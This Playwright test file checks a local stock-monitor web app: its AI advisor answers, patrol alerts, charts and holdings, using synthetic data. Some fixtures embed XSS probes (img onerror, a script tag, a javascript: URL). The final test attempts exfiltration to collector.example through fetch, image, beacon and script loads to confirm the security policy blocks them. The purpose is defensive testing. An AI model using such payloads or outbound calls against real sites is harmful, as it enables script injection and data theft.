// Agent, daily patrol and private state in a real browser. Synthetic holdings only.
const assert = require("node:assert/strict");
const { spawn } = require("node:child_process");
const fs = require("node:fs");
const net = require("node:net");
const os = require("node:os");
const path = require("node:path");
const { after, before, test } = require("node:test");
const { chromium } = require("playwright");

const root = path.resolve(__dirname, "..");
const out = path.join(root, "test-results", "agent-ui");
const stateDir = fs.mkdtempSync(path.join(os.tmpdir(), "sm-agent-"));
const HOLDINGS = [
  { symbol: "2330.TW", name: "台積電", qty: 1024, cost: 900, price: 1100, change_pct: 1.2, currency: "TWD" },
  { symbol: "2317.TW", name: "鴻海", qty: 2000, cost: 210, price: 200, change_pct: -6.1, currency: "TWD" },
  { symbol: "1101.TW", name: "台泥", qty: 1, cost: 20, price: 15, change_pct: 0, currency: "TWD" },
];
const SRC = [{ id: "E1", source: "台積電 · 本機持股", url: null, as_of: "2026-12-24", stale: false }, { id: "E2", source: "台積電 · 日線", url: "https://finance.yahoo.com/quote/2330.TW", as_of: "2026-12-24", stale: false }];
const row = (text, ...evidence) => ({ text, evidence });
const CARD = { symbol: "2330.TW", name: "台積電", weight_pct: 73.8, action: "考慮減碼", reason: null, signals: [row("占總持股 73.8%", "E1")], support: [row("台積電占總持股 73.8%", "E1")], against: [row("台積電收盤高於 50 日均線", "E2")], invalid_if: [row("台積電跌破 50 日均線 1,050 元", "E2")], sources: SRC };
const ADVICE = { status: "done", created_at: "2026-12-25T01:05:00Z", reviewed: 2, total: 3, items: [CARD], others: [], thin: [], missing: [], small: ["台泥"] };
const LIST = { status: "done", updating: false, error: null, period: "2026-11", as_of: "2026-12-24", items: Array.from({ length: 30 }, (_, i) => ({ symbol: `${3001 + i}.TW`, name: i ? `公司${i}` : "甲<img src=x onerror=alert(1)>", growth: 0.8 - i / 100, high: 0.95, close: 1234.5 })),
  history: [{ period: "2026-11", as_of: "2026-12-24", outcome: null }, { period: "2026-10", as_of: "2026-11-11", outcome: { final: true, through: "2026-12-11", list_pct: -1.25, average_pct: 0.5, etf_pct: 2 } }],
  backtest: { late: { vs_average: { months_won_pct: 77 }, pick_beats_average_pct: 49.5, worst_fall_pct: -28 }, yearly: { 2026: { list: 45, average: 9, etf: 26 } } } };
const json = (body, status = 200) => ({ status, contentType: "application/json", body: JSON.stringify(body) });
let server, browser, base;

before(async () => {
  fs.mkdirSync(out, { recursive: true });
  const socket = net.createServer();
  await new Promise((done) => socket.listen(0, "127.0.0.1", done));
  const port = socket.address().port;
  await new Promise((done) => socket.close(done));
  base = `http://127.0.0.1:${port}`;
  server = spawn(process.env.STOCKMONITOR_PYTHON || "python", ["scripts/api_server.py"], { cwd: root, stdio: "ignore", windowsHide: true, env: { ...process.env, STOCKMONITOR_PORT: String(port), STOCKMONITOR_STATE_DIR: stateDir } });
  for (let i = 0; i < 150; i++) { try { if ((await fetch(base + "/api/health")).ok) break; } catch {} await new Promise((r) => setTimeout(r, 100)); }
  browser = await chromium.launch({ headless: true, ...(process.platform === "win32" ? { channel: "msedge" } : {}) });
});
after(async () => { await browser?.close(); if (server?.exitCode === null) { server.kill(); await new Promise((r) => server.once("exit", r)); } fs.rmSync(stateDir, { recursive: true, force: true }); });

async function open(options = {}, setup = async () => {}) {
  const context = await browser.newContext({ viewport: { width: 1440, height: 960 }, ...options });
  await context.addInitScript((rows) => { if (!localStorage.getItem("SM_PORTFOLIO")) localStorage.setItem("SM_PORTFOLIO", JSON.stringify(rows)); }, HOLDINGS);
  const page = await context.newPage(), errors = [], external = [], patrols = [];
  page.on("pageerror", (e) => errors.push(e.message));
  page.on("request", (r) => { if (!r.url().startsWith(base)) external.push(r.url()); });
  await page.route("**/api/quote?**", (r) => r.fulfill(json({ fetched_at: "2026-12-24T06:00:00Z", quotes: Object.fromEntries(HOLDINGS.map((h) => [h.symbol, h])) })));
  await page.route("**/api/portfolio", (r) => r.fulfill(json({ holdings: [], fetched_at: "2026-12-24T06:00:00Z" })));
  await page.route("**/api/chart?**", (r) => r.fulfill(json({ chart: { result: [{ timestamp: [1, 2, 3], meta: {}, indicators: { quote: [{ close: [10, 12, 11] }] } }] } })));
  await page.route("**/api/agent/models", (r) => r.fulfill(json({ models: ["gpt-oss:20b", "gemma4:12b"], default: "gpt-oss:20b" })));
  await page.route("**/api/momentum", (r) => r.fulfill(json(LIST)));
  await page.route("**/api/advice", (r) => r.fulfill(json(ADVICE)));
  await page.route("**/api/patrol", (r) => { patrols.push(r.request().postDataJSON()); return r.fulfill(json({ day: "2026-12-25", status: "partial", created_at: "2026-12-25T01:00:00Z", checked: 2, total: 3, levels_set: 1,
    alerts: [{ symbol: "2317.TW", name: "鴻海", level: "medium", type: "move", text: "單日下跌 6.1% <img src=x onerror=alert(1)>", source: { name: "證交所", url: "https://www.twse.com.tw/", as_of: "2026-12-24" } }],
    missing: [{ symbol: "1101.TW", name: "台泥", reason: "查不到價格" }] })); });
  await setup(page);
  await page.goto(base);
  await page.waitForFunction(() => _state || _needsSetup);
  if (await page.locator("#setupPanel").isVisible()) await page.getByRole("button", { name: "正確，沿用" }).click();
  await page.waitForFunction(() => _state && document.querySelector("#patrolCount").textContent === "2/3");
  return { context, page, errors, external, patrols };
}

test("first screen puts money and patrol first, folds odd lots and fits desktop and phone", async () => {
  for (const [name, options] of [["1440-light", {}], ["1440-dark", { colorScheme: "dark" }], ["390-light", { viewport: { width: 390, height: 844 } }], ["390-dark", { viewport: { width: 390, height: 844 }, colorScheme: "dark" }]]) {
    const { context, page, errors, external, patrols } = await open(options);
    assert.deepEqual(patrols, [{ force: false }]);
    assert.ok((await page.locator(".hero-main").boundingBox()).y < 330, "total must be in the first screen");
    assert.match(await page.locator("#patrolTitle").innerText(), /1 件事需要你看/);
    assert.match(await page.locator("#patrolList").innerText(), /證交所 · 2026-12-24[\s\S]*未檢查.*台泥/);
    assert.equal(await page.locator("#patrolList img").count(), 0);
    assert.deepEqual(await page.locator("#twGrid > .stock-card .sc-name").allInnerTexts(), ["台積電", "鴻海"]);
    assert.match(await page.locator("#twGrid .tiny summary").innerText(), /1 檔 · 台泥/);
    assert.equal(await page.locator(".lab-only:visible").count(), 0);
    await page.waitForTimeout(150);
    for (const tab of ["總覽", "個股研究", "持股", "AI 顧問"]) {
      await page.getByRole("tab", { name: tab, exact: true }).click();
      assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth + 2), `${name} ${tab} overflows`);
      await page.screenshot({ path: path.join(out, `${name}-${tab}.png`) });
    }
    await page.getByRole("tab", { name: "持股", exact: true }).click();
    assert.ok(await page.locator("#settingTbody input.num").evaluateAll((all) => all.length > 0 && all.every((el) => el.scrollWidth <= el.clientWidth + 1)), "numbers must not be cut off");
    await page.getByRole("tab", { name: "總覽", exact: true }).click();
    await page.screenshot({ path: path.join(out, `${name}-full.png`), fullPage: true });
    assert.deepEqual(errors, []); assert.deepEqual(external, []); await context.close();
  }
});

test("daily advice shows progress, both sides and sources, and never invents a card", async () => {
  const posts = []; let polls = 0;
  const { context, page, errors, external } = await open({}, async (page) => {
    await page.unroute("**/api/advice");
    await page.route("**/api/advice", (r) => {
      if (r.request().method() === "POST") { posts.push(r.request().postDataJSON()); return r.fulfill(json({ status: "running", label: "分析台積電", done: 0, total: 2, items: [] })); }
      return r.fulfill(json(++polls === 1 ? { status: "running", label: "分析鴻海", done: 1, total: 2, items: [CARD] } : { ...ADVICE, others: [{ name: "聯發科", text: "RSI 80" }], items: [CARD,
        { ...CARD, symbol: "2317.TW", name: "鴻海<img src=x onerror=alert(1)>", against: [row("沒有來源的反對理由")] }, { ...CARD, symbol: "NVDA", name: "輝達", action: null, reason: "財報、估值與法人資料都太舊或缺少，今天不給建議", support: [], against: [], invalid_if: [] }] }));
    });
  });
  await page.getByText("分析台積電（1 / 2）").waitFor(); assert.equal(await page.locator("#adviceBtn").isDisabled(), true);
  await page.getByText("分析鴻海（2 / 2）").waitFor(); assert.equal(await page.locator(".advice-card").count(), 1);
  await page.waitForFunction(() => document.querySelectorAll(".advice-card").length === 3); assert.deepEqual(posts, [{ force: false }]);
  const cards = page.locator(".advice-card"), first = await cards.first().innerText();
  for (const text of ["考慮減碼", "支持的理由", "反對的理由", "什麼情況要重新考慮", "日線 · 2026-12-24"]) assert.ok(first.includes(text), text);
  assert.match(await cards.nth(1).innerText(), /沒有建議/); assert.doesNotMatch(await cards.nth(1).innerText(), /沒有來源的反對理由|考慮減碼/); assert.equal(await cards.locator("img").count(), 0);
  assert.match(await cards.nth(2).innerText(), /太舊或缺少/); assert.match(await page.locator("#adviceNotes").innerText(), /聯發科（RSI 80）[\s\S]*台泥[\s\S]*重新分析/);
  await page.locator("#adviceBtn").click(); await page.waitForFunction(() => adviceBtn.disabled); assert.deepEqual(posts[1], { force: true });
  assert.deepEqual(errors, []); assert.deepEqual(external, []); await context.close();
});

test("monthly list shows its limits, real results and a readable failure", async () => {
  const { context, page, errors, external } = await open();
  try {
    await page.evaluate(() => switchTab("universe"));
    await page.waitForFunction(() => document.querySelectorAll("#momentumRows tr").length === 10);
    assert.match(await page.locator("#momentumMeta").innerText(), /2026-11 月營收.*2026-12-24/);
    assert.match(await page.locator("#momentumFacts").innerText(), /77%[\s\S]*49\.5%[\s\S]*只挑一兩檔不可靠[\s\S]*-28%/);
    assert.match(await page.locator("#momentumRows tr").first().innerText(), /甲<img[\s\S]*\+80\.0%[\s\S]*-5\.0%[\s\S]*1,234\.5/);
    await page.locator("#momentumMore").click();
    assert.equal(await page.locator("#momentumRows tr").count(), 30);
    await page.locator("#momentumRecord > summary").click();
    assert.match(await page.locator("#momentumHistory").innerText(), /2026-10[\s\S]*已結算[\s\S]*-1\.25%[\s\S]*\+0\.50%[\s\S]*\+2\.00%/);
    await page.locator("#momentumPanel").screenshot({ path: path.join(out, "momentum-1440.png") });
    await page.setViewportSize({ width: 390, height: 844 });
    assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= 390));
    await page.locator("#momentumPanel").screenshot({ path: path.join(out, "momentum-390.png") });
    await page.setViewportSize({ width: 1440, height: 960 });
    await page.locator("#momentumRows button").nth(1).click();
    assert.equal(await page.locator("#researchSymbolInput").inputValue(), "3002.TW");
    await page.evaluate(() => switchTab("universe"));
    await page.unroute("**/api/momentum");
    await page.route("**/api/momentum", (r) => r.fulfill(json({ status: "error", updating: false, error: "行情來源暫時無法讀取，這次不產生名單" })));
    await page.evaluate(() => startMomentum());
    await page.waitForFunction(() => document.querySelector("#momentumMeta").textContent.includes("這次不產生名單"));
    assert.equal(await page.locator("#momentumRows tr").count(), 0);
    assert.deepEqual([errors, external], [[], []]);
  } finally { await context.close(); }
});
test("quiet days, thin data and failures are not mixed up", async () => {
  const { context, page, errors } = await open();
  const title = (data) => page.evaluate((d) => { renderAdvice({ status: "done", created_at: "2026-12-25T01:05:00Z", reviewed: 2, items: [], ...d }); return adviceTitle.textContent; }, data);
  assert.equal(await title({}), "今天不用動作");
  assert.equal(await title({ thin: [{ name: "台積電", reason: "收盤價太舊" }] }), "部分持股資料不足，無法判斷");
  assert.equal(await title({ items: [{ ...CARD, action: "續抱" }] }), "今天可以先不動作");
  assert.equal(await title({ items: [{ ...CARD, action: null, reason: "連不到本機 AI" }] }), "1 檔有提醒，但今天不給建議");
  assert.equal(await title({ status: "error", error: "x" }), "今天的建議沒有完成");
  await title({ status: "empty" }); assert.equal(await page.locator("#advicePanel").isVisible(), false);
  assert.deepEqual(errors, []); await context.close();
});

test("candles follow the chosen market colours", async () => {
  const { context, page } = await open();
  try {
    const read = () => page.evaluate(() => [chartColor("--up"), chartColor("--down"), document.querySelector("#candleLegend").textContent]);
    const [up, down, legend] = await read();
    assert.match(legend, /紅：上漲/);
    await page.evaluate(() => setMarketColor("us"));
    assert.deepEqual(await read(), [down, up, "綠：上漲 · 紅：下跌"]);
  } finally { await context.close(); }
});
test("moving averages can be changed, refuse bad input and survive a reload", async () => {
  const days = (n) => Array.from({ length: n }, (_, i) => 1.7e9 + i * 86400), series = (n) => ({ chart: { result: [{ timestamp: days(500).slice(-n), meta: { exchangeTimezoneName: "Asia/Taipei" }, indicators: { quote: [{ close: Array.from({ length: n }, (_, i) => 1000 + i), open: Array(n).fill(1000), high: Array(n).fill(1600), low: Array(n).fill(900), volume: Array(n).fill(1000) }] } }] } });
  const { context, page, errors } = await open({}, async (p) => { await p.unroute("**/api/chart?**"); await p.route("**/api/chart?**", (r) => r.fulfill(json(series(r.request().url().includes("range=2y") ? 500 : 62)))); });
  try {
    await page.evaluate(() => openStockResearch("2330.TW"));
    await page.waitForFunction(() => /MA20 .*MA50/.test(document.querySelector("#maLegend").textContent), null, { timeout: 8000 });
    await page.getByRole("button", { name: "台股常用" }).click();
    await page.waitForFunction(() => /MA5 .*MA10 .*MA20 .*MA60 .*MA120 .*MA240 [\d,]+/.test(document.querySelector("#maLegend").textContent), null, { timeout: 8000 });
    await page.locator("#maPeriods").fill("0, 9999"); await page.locator("#maPeriods").press("Enter");
    assert.match(await page.locator("#maStatus").innerText(), /2 到 480/);
    await page.locator("#maPeriods").fill("60 10"); await page.locator("#maPeriods").press("Enter");
    assert.match(await page.locator("#maLegend").innerText(), /^MA10[^]*MA60/);
    const taiwan = page.locator("#tab-analysis .tw-only:not(.lab-only)");
    assert.deepEqual([await taiwan.count(), await taiwan.first().isVisible(), await page.locator(".us-only").isVisible()], [4, true, false]);
    await page.evaluate(() => openStockResearch("NVDA"));
    for (const block of await taiwan.all()) assert.equal(await block.isVisible(), false);
    assert.equal(await page.locator(".us-only").isVisible(), true);
    const pressed = (name) => page.locator(".market-pick").getByRole("button", { name }).getAttribute("aria-pressed");
    assert.deepEqual([await pressed("美股"), await pressed("台股")], ["true", "false"]);
    assert.match(await page.locator("#researchMeta").innerText(), /NVDA · 美股/);
    await page.locator(".market-pick").getByRole("button", { name: "台股" }).click();
    assert.equal(await page.locator("#analysisLayout").isVisible(), false);
    assert.equal(await page.locator("#researchSymbolInput").inputValue(), "");
    assert.equal((await page.locator("#analysisSymbol option").allInnerTexts()).slice(1).every((text) => /\.TWO?\)$/.test(text)), true);
    await page.reload(); await page.waitForFunction(() => _state);
    assert.equal(await page.locator("#maPeriods").inputValue(), "10, 60");
    assert.deepEqual(errors, []);
  } finally { await context.close(); }
});
test("the agent asks for a market and the button answers it", async () => {
  const asked = [], choices = [{ label: "台股", question: "台股：推薦股票" }, { label: "美股", question: "美股：推薦股票" }];
  const { context, page, errors } = await open({}, async (p) => {
    await p.route("**/api/agent/ask", (r) => { asked.push(r.request().postDataJSON().question); return r.fulfill(json({ id: "m" + asked.length })); });
    await p.route("**/api/agent/runs/*", (r) => r.fulfill(json({ status: "done", steps: [], result: { claims: [], sources: [], removed: [], gaps: [], drafts: [], assumed: [], ...(asked.length === 1 ? { message: "你想找哪個市場的股票？", choices } : { message: "好" }) } })));
  });
  try {
    await page.locator("#homeAsk").fill("推薦股票"); await page.locator("#homeAsk").press("Enter");
    const chat = page.locator("#advisorChat"), button = chat.getByRole("button", { name: "台股" });
    await button.click({ timeout: 8000 });
    await chat.getByText("好", { exact: true }).waitFor({ timeout: 8000 });
    assert.deepEqual(asked, ["推薦股票", "台股：推薦股票"]);
    assert.equal(await button.isDisabled(), true);
    assert.deepEqual(errors, []);
  } finally { await context.close(); }
});
test("portfolio charts split Taiwan and US holdings", async () => {
  const { context, page, errors } = await open();
  try {
    await page.evaluate(() => { portfolioPositions = () => [["2330.TW", "台積電", "TWD", 300, 60, 25], ["2317.TW", "鴻海", "TWD", 100, -20, -16.67], ["NVDA", "輝達", "USD", 20, -5, -20]].map(([symbol, name, currency, market_value, pnl_total, pnl_pct]) => ({ symbol, name, currency, market_value, pnl_total, pnl_pct })); getUsdTwd = () => 30; toTwd = (v, c) => c === "USD" ? v * 30 : v; switchTab("charts"); initCharts(); });
    const text = (id) => page.locator(id).innerText().then((value) => value.replace(/\s+/g, " "));
    assert.match(await text("#marketSplit"), /台股 40\.0% 美股 60\.0%/);
    assert.match(await text("#allocationChart"), /台股 NT\$400 · 40\.0% 台積電 NT\$300 · 30\.0% 鴻海 NT\$100 · 10\.0% 美股 NT\$600 · 60\.0% 輝達/);
    assert.match(await text("#pnlChart"), /台股 合計 \+NT\$40 台積電 \+NT\$60 鴻海 −NT\$20 美股 合計 −NT\$150/);
    const pick = page.locator("#holdingMarket"); await pick.getByRole("button", { name: "美股" }).click();
    assert.match(await text("#allocationChart"), /^美股 US\$20 · 100\.0% 輝達 US\$20 · 100\.0%$/);
    assert.equal(await page.locator("#marketSplit").innerText(), "");
    await pick.getByRole("button", { name: "台股" }).click();
    assert.doesNotMatch(await text("#trendChart"), /輝達/);
    assert.deepEqual(errors, []);
  } finally { await context.close(); }
});
test("holdings pages split by market without losing hidden rows, and the exchange rate stays live", async () => {
  let rate = 32.5;
  const { context, page, errors } = await open({}, (p) => p.route("**/api/quote?**", (r) => { const names = new URL(r.request().url()).searchParams.get("symbols").split(","); return r.fulfill(json({ status: "live", fetched_at: new Date().toISOString(), failed: [], quotes: Object.fromEntries(names.map((s) => [s, { price: s === "TWD=X" ? rate : 100, change: 1, change_pct: 0.5, currency: s.endsWith("=X") || s.includes(".TW") ? "TWD" : "USD" }])) })); }));
  try {
    await page.waitForFunction(() => document.querySelector("#fxLive").textContent.includes("32.500"), null, { timeout: 8000 });
    rate = 33; await page.evaluate(() => fetchFx());
    assert.match(await page.locator("#fxLive").innerText(), /33\.000/);
    assert.equal(await page.evaluate(() => getUsdTwd()), 33);
    assert.equal(await page.locator("#holdingMarket").isVisible(), false);
    await page.evaluate(() => { _localPortfolio = [["NVDA", "輝達", "USD"], ["2330.TW", "台積電", "TWD"], ["AAPL", "蘋果", "USD"]].map(([symbol, name, currency]) => recalcHolding({ symbol, name, currency, qty: 1, cost: 80, price: 100 })); switchTab("settings"); });
    const rows = () => page.locator("#settingTbody tr:visible").evaluateAll((all) => all.map((row) => row.querySelector("input")?.value || row.innerText.replace(/\s+/g, " ").trim()));
    assert.deepEqual((await rows()).map((text) => text.slice(0, 8)), ["台股 · 1 檔", "2330.TW", "美股 · 2 檔", "NVDA", "AAPL"]);
    const pick = page.locator("#holdingMarket"); await pick.getByRole("button", { name: "美股" }).click();
    assert.deepEqual((await rows()).slice(1), ["NVDA", "AAPL"]);
    assert.deepEqual(await page.evaluate(() => typedHoldings().map((h) => h.symbol)), ["NVDA", "2330.TW", "AAPL"]);
    await page.evaluate(() => switchTab("sltp")); assert.equal(await page.locator("#sltpTbody tr:visible").count(), 3);
    await page.evaluate(() => { setHoldingMarket("all"); switchTab("settings"); renderPortfolioRisk({ valuation_complete: true, known_market_value_subtotal_twd: 400, total_market_value_twd: 400, largest_position_pct: 50, positions: [["NVDA", "USD", 200], ["2330.TW", "TWD", 100], ["AAPL", "USD", 100]].map(([symbol, currency, value]) => ({ symbol, currency, market_value_twd: value, weight_pct: value / 4, issues: [] })) }); });
    const risk = (await page.locator("#riskResult").innerText()).replace(/\s+/g, " ");
    assert.match(risk, /台股 · 1 檔 市值 TWD 100[^美]*占總資產 25/); assert.match(risk, /美股 · 2 檔 市值 TWD 300.*最大單檔 輝達（NVDA），占美股 66\.67/);
    assert.deepEqual(errors, []);
  } finally { await context.close(); }
});
test("market colours and advanced mode survive a reload", async () => {
  const { context, page, errors } = await open();
  const color = () => page.locator("#twGrid .sc-change").first().evaluate((el) => getComputedStyle(el).color);
  const tw = await color(); await page.locator("#marketColorBtn").click(); assert.notEqual(await color(), tw);
  await page.locator("#labBtn").click(); await page.reload(); await page.waitForFunction(() => _state);
  assert.notEqual(await color(), tw); assert.equal(await page.evaluate(() => document.body.dataset.lab), "on");
  assert.deepEqual(errors, []); await context.close();
});

test("agent answer shows sources per claim, hides unsourced text and needs a click to change data", async () => {
  let asked, polls = 0, resolved = [];
  const { context, page, errors, external } = await open({}, async (page) => {
    await page.route("**/api/agent/ask", (r) => { asked = r.request().postDataJSON(); return r.fulfill(json({ id: "run1" })); });
    await page.route("**/api/agent/runs/run1", (r) => r.fulfill(json(++polls === 1 ? { status: "running", steps: [{ tool: "get_price", label: "查價並比對來源", target: "2330.TW", ok: true }] } : { status: "done", steps: [{ tool: "get_price", label: "查價並比對來源", target: "2330.TW", ok: true }], result: {
      claims: [{ kind: "advice", text: "先觀望 <script>alert(1)</script>", evidence: ["E1"], stale: true }, { kind: "advice", text: "沒有來源的建議", evidence: [] }, { kind: "fact", text: "指向不存在的來源", evidence: ["E9"] }],
      removed: [{ text: "x" }], gaps: ["查新聞標題：讀不到"], sources: [{ id: "E1", source: "證交所", url: "https://www.twse.com.tw/", as_of: "2026-10-22", stale: true, preview: "{}" }, { id: "E2", source: "壞連結", url: "javascript:alert(1)", as_of: null, preview: "" }],
      drafts: [{ id: "d1", kind: "sltp", action: "set_levels", symbol: "2330.TW", before: null, after: { slPrice: 950 } }] } })));
    await page.route("**/api/agent/draft", async (r) => { resolved.push(r.request().postDataJSON()); const state = await (await fetch(base + "/api/state")).json(); return r.fulfill(json({ ...state, sltp: { "2330.TW": { slPrice: 950 } } })); });
  });
  const criteria = { market: "", family: "ci", max_pe: 15, min_yield: 4 };
  await page.evaluate((c) => localStorage.setItem("SM_SCREEN_STRATEGIES_V2", JSON.stringify({ version: 2, items: [{ name: "存股", criteria: c, created_at: "x" }] })), criteria);
  await page.locator("#homeAsk").fill("台積電停損設 950"); await page.keyboard.press("Enter");
  await page.getByText("修改草稿 · 2330.TW").waitFor();
  assert.deepEqual(asked, { question: "台積電停損設 950", model: "gpt-oss:20b", strategies: [{ name: "存股", criteria }] });
  const answer = page.locator("#advisorChat .msg.ai").last(), text = await answer.innerText();
  assert.match(text, /先觀望 <script>/); assert.match(text, /證交所 · 2026-10-22\s*資料較舊/); assert.match(text, /1 條內容因來源不足沒有顯示/);
  assert.doesNotMatch(text, /沒有來源的建議|指向不存在的來源/);
  assert.equal(await answer.locator('a[href^="javascript"]').count(), 0);
  assert.deepEqual(resolved, []);
  await page.screenshot({ path: path.join(out, "agent-answer.png") });
  await page.getByRole("button", { name: "確認修改" }).click(); await page.getByText("已更新，可在「持股」頁復原").waitFor();
  assert.deepEqual(resolved, [{ id: "d1", accept: true }]);
  assert.deepEqual(errors, []); assert.deepEqual(external, []); await context.close();
});

test("watchlist and holdings persist on the server and can be undone", async () => {
  const { context, page, errors } = await open();
  await page.locator("#watchInput").fill("AAPL"); await page.getByRole("button", { name: "加入觀察" }).click();
  await page.getByText("已加入 AAPL").waitFor(); assert.match(await page.locator("#wlGrid").innerText(), /AAPL/);
  await page.getByRole("tab", { name: "持股", exact: true }).click(); page.on("dialog", (d) => d.accept());
  await page.locator("#undoStateBtn").click(); await page.getByText("已復原上一次變更").waitFor();
  assert.equal((await (await fetch(base + "/api/state")).json()).watchlist.includes("AAPL"), false);
  const second = await browser.newContext(); const other = await second.newPage();
  await other.route("**/api/momentum", (r) => r.fulfill(json({ status: "none" }))); await other.route("**/api/advice", (r) => r.fulfill(json({ status: "empty" }))); await other.route("**/api/patrol", (r) => r.fulfill(json({ status: "empty" }))); await other.goto(base); await other.waitForFunction(() => _state);
  assert.deepEqual(await other.evaluate(() => _localPortfolio.map((h) => h.symbol).sort()), ["1101.TW", "2317.TW", "2330.TW"]);
  assert.deepEqual(errors, []); await second.close(); await context.close();
});

test("agent and patrol failures stay readable", async () => {
  const { context, page, errors } = await open({}, (page) => page.route("**/api/agent/ask", (r) => r.fulfill(json({ error: "上一個問題還在處理中" }, 409))));
  await page.locator("#fcToggle").click(); await page.locator("#fcInput").fill("風險？"); await page.locator("#fcSend").click();
  await page.locator("#fcBody").getByText("上一個問題還在處理中").waitFor(); assert.equal(await page.locator("#fcSend").isEnabled(), true);
  await page.route("**/api/patrol", (r) => r.fulfill(json({ error: "本機資料庫暫時無法讀寫" }, 503))); await page.locator("#fcToggle").click(); await page.locator("#patrolBtn").click();
  await page.getByText("巡檢沒有完成").waitFor(); assert.equal(await page.locator("#patrolBtn").isEnabled(), true);
  assert.deepEqual(errors, []); await context.close();
});

test("the page cannot send data anywhere except this server", async () => {
  const { context, page } = await open();
  const blocked = await page.evaluate(async () => {
    const seen = []; document.addEventListener("securitypolicyviolation", (e) => seen.push(e.effectiveDirective));
    await fetch("https://collector.example/?d=1").catch(() => {}); new Image().src = "https://collector.example/x.png"; navigator.sendBeacon("https://collector.example/", "x");
    const script = document.createElement("script"); script.src = "https://collector.example/x.js"; document.body.append(script);
    await new Promise((r) => setTimeout(r, 300)); return [...new Set(seen)].sort();
  });
  assert.deepEqual(blocked, ["connect-src", "img-src", "script-src-elem"]);
  await context.close();
});
